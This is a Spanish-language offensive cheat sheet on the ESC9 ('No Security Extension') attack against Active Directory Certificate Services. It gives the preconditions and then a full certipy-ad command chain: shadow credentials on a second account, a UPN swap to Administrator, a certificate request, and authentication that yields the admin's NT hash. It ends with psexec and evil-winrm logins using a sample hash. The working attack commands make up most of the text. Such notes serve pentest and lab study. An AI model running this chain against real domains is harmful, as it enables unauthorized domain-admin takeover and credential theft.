# ADCS Attacks 

Tags: #Windows #PrivEsc #ESC #Linux #ADCS #ESC9

# ESC9 - No Security Extension

## ¿Por qué funciona?

* El flag `CT_FLAG_NO_SECURITY_EXTENSION` hace que el certificado **no incluya el SID** del solicitante (extensión `szOID_NTDS_CA_SECURITY_EXT`)
* Sin SID, el DC mapea el certificado **solo por UPN** → mapeo débil
* Con **GenericWrite** sobre un usuario A → cambiamos su UPN al de la víctima (ej. `administrator`) → pedimos certificado como A → el certificado sale con UPN `administrator`
* Regresamos el UPN de A a su valor original → al autenticar, el DC busca `administrator` → nos da su TGT

! Requiere que el DC **no** esté en full enforcement → `StrongCertificateBindingEnforcement` = `0` o `1`
! Desde febrero 2025 el default es full enforcement (`2`) → revisar el registro del DC

---

El template no incluye la extensión de seguridad con el SID en los certificados. Combinado con permisos de escritura sobre una cuenta, permite obtener un certificado que el DC mapea a otro usuario.

Requisitos (todos deben cumplirse):
* **Enrollment Flag** → `NoSecurityExtension`
* **EKU de autenticación** → `Client Authentication`
* **Enrollment Rights** → la cuenta controlada debe poder inscribirse
* **GenericWrite** / **WriteProperty** sobre una cuenta (para modificar su `userPrincipalName`)
* **DC** → `StrongCertificateBindingEnforcement` ≠ `2`, o Schannel con `CertificateMappingMethods` que incluya UPN (`0x4`)

## Enumeración General 

```bash 
# Buscar certificados vulnerables 
❯ certipy-ad find -u 'user' -p 'P@$$w0rd123!' -dc-ip IP_DC -vulnerable -stdout

❯ certipy-ad find -u 'user' -hashes :hash -dc-ip IP_DC -vulnerable -stdout


Donde se obtiene:
	- CA Name 
	- Template Name  
	- Enrollment Rights -> (Quién puede solicitar el certificado directamente)
```

## ESC9 - Forma 1

```bash 
NOTA: Se necesitan dos usuarios controlados por nosotros
Condiciones:
	- El UserA tiene 'GeneriWrite' sobre UserB
	- UserB tiene 'Enrollment Rights' sobre el template vulnerable ESC9
```

```bash 
Paso 1:
# Obtener el hash del usuario B con el usuario A
❯ certipy-ad shadow auto -u 'UserA@domain.local' -p 'P@$$w0rd123!' -account 'UserB'

# Forma con hash 
❯ certipy-ad shadow auto -u 'UserA@domain.local' -hashes :hash -account 'UserB' -dc-ip IP_DC


Paso 2:
# Cambiar el 'userPrincipalName' del usuario B para ser 'Administrator'
❯ certipy-ad account update -u 'UserA@domain.local' -p 'P@$$w0rd123!' -user 'UserB' -upn Administrator 

# Forma con hash 
❯ certipy-ad account update -u 'UserA@domain.local' -hashes :hash -user 'UserB' -upn Administrator 

Paso 3:
# Solicitar el certificado como administrator '.pfx'
❯ certipy-ad req -u 'UserB@domain.local' -hashes hash -ca 'CA_Name' -template 'Template_Name' -dc-ip IP_DC

Paso 4:
# Regresar al original 
❯ certipy-ad account update -u 'UserA@domain.local' -p 'P@$$w0rd123!' -user 'UserB' -upn UserB@domain.com 

# Forma con hash 
❯ certipy-ad account update -u 'UserA@domain.local' -hashes :hash -user 'UserB' -upn UserB@domain.com  

Paso 5:
# Autenticarse usando el certificado obteniendo un TGT para obtener el HASH NTLM
❯ certipy-ad auth -pfx administrator.pfx -domain domain.local -dc-ip IP_DC
```

```bash 
Paso 6:
# Ingresar como la cuenta Administrator 
❯ impacket-psexec administrator@<IP> -hashes :NThash
❯ evil-winrm -i IP_DC -u 'Administrator' -H '4366ec0f86e29be2a4a5e87a1ba922ec'
```

